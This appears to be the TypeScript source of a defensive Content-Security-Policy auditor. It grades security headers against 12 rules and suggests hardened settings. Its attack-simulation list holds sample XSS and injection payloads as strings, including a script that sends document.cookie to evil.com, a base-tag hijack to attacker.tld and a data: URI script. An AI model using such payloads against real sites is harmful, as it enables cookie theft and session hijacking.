/**
 * CSPSmith 12-Rule Browser Security Auditor, XSS Bypass Simulator & Nonce Hardener
 * Author: Jatin Sharma (https://jatinsh.netlify.app/)
 */

import {
  AttackVectorResult,
  CspAuditReport,
  CspFinding,
  SecurityHeadersBundle,
  Severity
} from '../types.js';
import { CspParser } from './cspParser.js';

const SEVERITY_PENALTY: Record<Severity, number> = {
  critical: 24,
  high: 14,
  medium: 8,
  low: 4
};

function computeGrade(score: number): CspAuditReport['grade'] {
  if (score >= 93) return 'A+';
  if (score >= 82) return 'A';
  if (score >= 68) return 'B';
  if (score >= 50) return 'C';
  return 'F';
}

export class CspAuditor {
  static audit(bundle: SecurityHeadersBundle): CspAuditReport {
    const directives = CspParser.parseDirectives(bundle.csp);
    const findings: CspFinding[] = [];

    const scriptSrc = directives['script-src'] || directives['default-src'] || [];
    const styleSrc = directives['style-src'] || directives['default-src'] || [];
    const hasScriptNonceOrHash = scriptSrc.some(
      (v) => v.startsWith("'nonce-") || v.startsWith("'sha256-") || v.startsWith("'sha384-")
    );
    const hasStrictDynamic = scriptSrc.includes("'strict-dynamic'");

    // CSP-001: unsafe-inline in script-src (effective when no nonce/hash)
    if (scriptSrc.length === 0 || (scriptSrc.includes("'unsafe-inline'") && !hasScriptNonceOrHash)) {
      findings.push({
        id: 'csp-001',
        ruleId: 'CSP-001',
        severity: 'critical',
        directive: 'script-src',
        title: "Inline Script Execution Allowed ('unsafe-inline' / missing script-src)",
        description:
          'Without a nonce or hash, any injected <script> or onclick= attribute executes immediately.',
        remediation: "Replace 'unsafe-inline' with per-request 'nonce-<random>' and 'strict-dynamic'."
      });
    }

    // CSP-002: unsafe-eval
    if (scriptSrc.includes("'unsafe-eval'")) {
      findings.push({
        id: 'csp-002',
        ruleId: 'CSP-002',
        severity: 'critical',
        directive: 'script-src',
        title: "Dynamic Code Evaluation Enabled ('unsafe-eval')",
        description: "Allows eval(), new Function(), and string-based setTimeout() XSS gadgets.",
        remediation: "Remove 'unsafe-eval' from script-src and refactor dynamic expressions."
      });
    }

    // CSP-003: Wildcard / http: / data: in script-src
    if (scriptSrc.some((v) => v === '*' || v === 'http:' || v === 'data:' || v === 'https:')) {
      findings.push({
        id: 'csp-003',
        ruleId: 'CSP-003',
        severity: 'critical',
        directive: 'script-src',
        title: 'Overly Broad Script Source (*, http:, https:, or data:)',
        description: 'Attackers can load arbitrary payloads from data: URIs or unverified third-party origins.',
        remediation: "Restrict script-src to 'strict-dynamic' with nonces or explicit pinned hosts."
      });
    }

    // CSP-004: Missing object-src 'none'
    const objSrc = directives['object-src'];
    if (!objSrc || !objSrc.includes("'none'")) {
      findings.push({
        id: 'csp-004',
        ruleId: 'CSP-004',
        severity: 'high',
        directive: 'object-src',
        title: "Missing object-src 'none'",
        description: 'Legacy plugin elements (<object>, <embed>) can execute active content.',
        remediation: "Set object-src 'none' explicitly."
      });
    }

    // CSP-005: Missing base-uri
    const baseUri = directives['base-uri'];
    if (!baseUri || (!baseUri.includes("'none'") && !baseUri.includes("'self'"))) {
      findings.push({
        id: 'csp-005',
        ruleId: 'CSP-005',
        severity: 'high',
        directive: 'base-uri',
        title: "Missing base-uri 'none' or 'self'",
        description: 'Allows <base href="https://evil.com/"> injection to hijack relative script URLs.',
        remediation: "Set base-uri 'none' (or 'self' if relative base tags are required)."
      });
    }

    // CSP-006: Clickjacking protection (frame-ancestors & X-Frame-Options)
    const frameAncestors = directives['frame-ancestors'];
    const hasXfo = Boolean(bundle.xFrameOptions && /^(DENY|SAMEORIGIN)$/i.test(bundle.xFrameOptions.trim()));
    if (!frameAncestors && !hasXfo) {
      findings.push({
        id: 'csp-006',
        ruleId: 'CSP-006',
        severity: 'high',
        directive: 'frame-ancestors',
        title: 'Clickjacking Vulnerability (Missing frame-ancestors & X-Frame-Options)',
        description: 'Your app can be embedded inside an attacker-controlled invisible <iframe>.',
        remediation: "Add frame-ancestors 'none' to CSP and X-Frame-Options: DENY."
      });
    }

    // CSP-007: HSTS check
    const maxAgeMatch = bundle.hsts?.match(/max-age=(\d+)/i);
    const maxAge = maxAgeMatch ? Number(maxAgeMatch[1]) : 0;
    if (!bundle.hsts || maxAge < 31536000 || !/includeSubDomains/i.test(bundle.hsts)) {
      findings.push({
        id: 'csp-007',
        ruleId: 'CSP-007',
        severity: 'high',
        directive: 'Strict-Transport-Security',
        title: 'Missing or Weak HSTS Policy',
        description: `HSTS max-age (${maxAge}s) is below 1 year (31536000s) or omits includeSubDomains.`,
        remediation: 'Set Strict-Transport-Security: max-age=63072000; includeSubDomains; preload.'
      });
    }

    // CSP-008: unsafe-inline in style-src without nonce
    const hasStyleNonce = styleSrc.some((v) => v.startsWith("'nonce-") || v.startsWith("'sha256-"));
    if (styleSrc.includes("'unsafe-inline'") && !hasStyleNonce) {
      findings.push({
        id: 'csp-008',
        ruleId: 'CSP-008',
        severity: 'medium',
        directive: 'style-src',
        title: "Unscoped 'unsafe-inline' in style-src",
        description: 'Permits CSS attribute-selector exfiltration attacks on sensitive DOM tokens.',
        remediation: "Adopt nonces/hashes for inline styles or keep style-src 'self'."
      });
    }

    // CSP-009: Missing form-action
    if (!directives['form-action']) {
      findings.push({
        id: 'csp-009',
        ruleId: 'CSP-009',
        severity: 'medium',
        directive: 'form-action',
        title: 'Missing form-action Directive',
        description: 'Injected HTML forms can submit credentials to external attacker endpoints.',
        remediation: "Restrict form submissions with form-action 'self'."
      });
    }

    // CSP-010: Missing Permissions-Policy
    if (!bundle.permissionsPolicy || !bundle.permissionsPolicy.trim()) {
      findings.push({
        id: 'csp-010',
        ruleId: 'CSP-010',
        severity: 'medium',
        directive: 'Permissions-Policy',
        title: 'Missing Permissions-Policy Header',
        description: 'Third-party frames are not explicitly blocked from camera, microphone, or geolocation.',
        remediation: 'Set Permissions-Policy: camera=(), microphone=(), geolocation=().'
      });
    }

    // CSP-011: Missing X-Content-Type-Options: nosniff
    if (!bundle.xContentTypeOptions || bundle.xContentTypeOptions.trim().toLowerCase() !== 'nosniff') {
      findings.push({
        id: 'csp-011',
        ruleId: 'CSP-011',
        severity: 'low',
        directive: 'X-Content-Type-Options',
        title: 'Missing X-Content-Type-Options: nosniff',
        description: 'Browsers may MIME-sniff uploaded text/plain assets as executable HTML/JS.',
        remediation: 'Set X-Content-Type-Options: nosniff.'
      });
    }

    // CSP-012: Missing reporting or upgrade-insecure-requests
    if (!directives['report-uri'] && !directives['report-to']) {
      findings.push({
        id: 'csp-012',
        ruleId: 'CSP-012',
        severity: 'low',
        directive: 'report-uri',
        title: 'No CSP Violation Telemetry Endpoint',
        description: 'Blocked XSS attempts and third-party regressions go unreported in production.',
        remediation: 'Add report-uri /api/csp-report (or report-to csp-endpoint).'
      });
    }

    // Attack Vector Simulation
    const allowsInline = scriptSrc.length === 0 || (scriptSrc.includes("'unsafe-inline'") && !hasScriptNonceOrHash);
    const allowsEval = scriptSrc.includes("'unsafe-eval'");
    const allowsDataScript = scriptSrc.includes('*') || scriptSrc.includes('data:');
    const allowsFraming = !frameAncestors && !hasXfo;
    const allowsBaseHijack = !baseUri || (!baseUri.includes("'none'") && !baseUri.includes("'self'"));
    const allowsDowngrade = maxAge < 31536000 && !directives['upgrade-insecure-requests'];

    const attackSimulation: AttackVectorResult[] = [
      {
        vectorId: 'ATK-01',
        name: 'Inline Reflected XSS',
        payload: '<script>fetch("https://evil.com?"+document.cookie)</script>',
        blocked: !allowsInline,
        reason: allowsInline
          ? "Blocked? NO — 'unsafe-inline' or missing script-src executes inline tags."
          : hasStrictDynamic
            ? "Blocked by 'nonce-*' + 'strict-dynamic'."
            : 'Blocked by script-src nonce/strict origin.'
      },
      {
        vectorId: 'ATK-02',
        name: 'DOM Eval Gadget XSS',
        payload: 'new Function("alert(document.domain)")()',
        blocked: !allowsEval,
        reason: allowsEval ? "Allowed because 'unsafe-eval' is present." : "Blocked because 'unsafe-eval' is omitted."
      },
      {
        vectorId: 'ATK-03',
        name: 'data: URI Script Injection',
        payload: '<script src="data:text/javascript,alert(1)"></script>',
        blocked: !allowsDataScript,
        reason: allowsDataScript ? 'Allowed via wildcard * or data: in script-src.' : 'Blocked by script-src.'
      },
      {
        vectorId: 'ATK-04',
        name: 'Invisible Iframe Clickjacking',
        payload: '<iframe src="https://app.example.com/billing" style="opacity:0"></iframe>',
        blocked: !allowsFraming,
        reason: allowsFraming
          ? 'Allowed — missing frame-ancestors and X-Frame-Options.'
          : 'Blocked by frame-ancestors / X-Frame-Options.'
      },
      {
        vectorId: 'ATK-05',
        name: '<base> Tag Relative URL Hijack',
        payload: '<base href="https://attacker.tld/">',
        blocked: !allowsBaseHijack,
        reason: allowsBaseHijack ? 'Allowed — missing base-uri restriction.' : "Blocked by base-uri 'none'/'self'."
      },
      {
        vectorId: 'ATK-06',
        name: 'MITM HTTP Downgrade',
        payload: 'http://app.example.com/login (plaintext)',
        blocked: !allowsDowngrade,
        reason: allowsDowngrade
          ? 'Vulnerable — weak/missing HSTS & no upgrade-insecure-requests.'
          : 'Mitigated by HSTS >= 1yr / upgrade-insecure-requests.'
      }
    ];

    let score = 100;
    for (const f of findings) {
      score -= SEVERITY_PENALTY[f.severity];
    }
    score = Math.max(0, Math.min(100, score));

    const hardenedCsp = [
      "default-src 'none'",
      "script-src 'nonce-__CSP_NONCE__' 'strict-dynamic'",
      "style-src 'self' 'nonce-__CSP_NONCE__'",
      "img-src 'self' data:",
      "font-src 'self'",
      "connect-src 'self'",
      "object-src 'none'",
      "base-uri 'none'",
      "form-action 'self'",
      "frame-ancestors 'none'",
      'upgrade-insecure-requests',
      'report-uri /api/csp-report'
    ].join('; ');

    const hardenedNextConfig = `// next.config.mjs — Hardened by CSPSmith
const securityHeaders = [
  { key: 'Content-Security-Policy', value: "${hardenedCsp}" },
  { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains; preload' },
  { key: 'X-Frame-Options', value: 'DENY' },
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' }
];`;

    return {
      bundleName: bundle.name,
      healthScore: score,
      grade: computeGrade(score),
      directives,
      findings,
      attackSimulation,
      hardenedCsp,
      hardenedNextConfig
    };
  }

  static toMarkdown(report: CspAuditReport): string {
    const lines = [
      `# CSPSmith Security Audit — \`${report.bundleName}\``,
      '',
      `- **Health Score:** ${report.healthScore}/100 (**Grade ${report.grade}**)`,
      `- **Findings:** ${report.findings.length}`,
      `- **Attack Vectors Blocked:** ${report.attackSimulation.filter((a) => a.blocked).length}/${report.attackSimulation.length}`,
      '',
      '## Findings',
      ''
    ];
    for (const f of report.findings) {
      lines.push(`- **[${f.severity.toUpperCase()}] ${f.ruleId} (${f.directive}):** ${f.title} — ${f.remediation}`);
    }
    lines.push('', '## Hardened CSP', '', '```http', `Content-Security-Policy: ${report.hardenedCsp}`, '```');
    return lines.join('\n');
  }
}
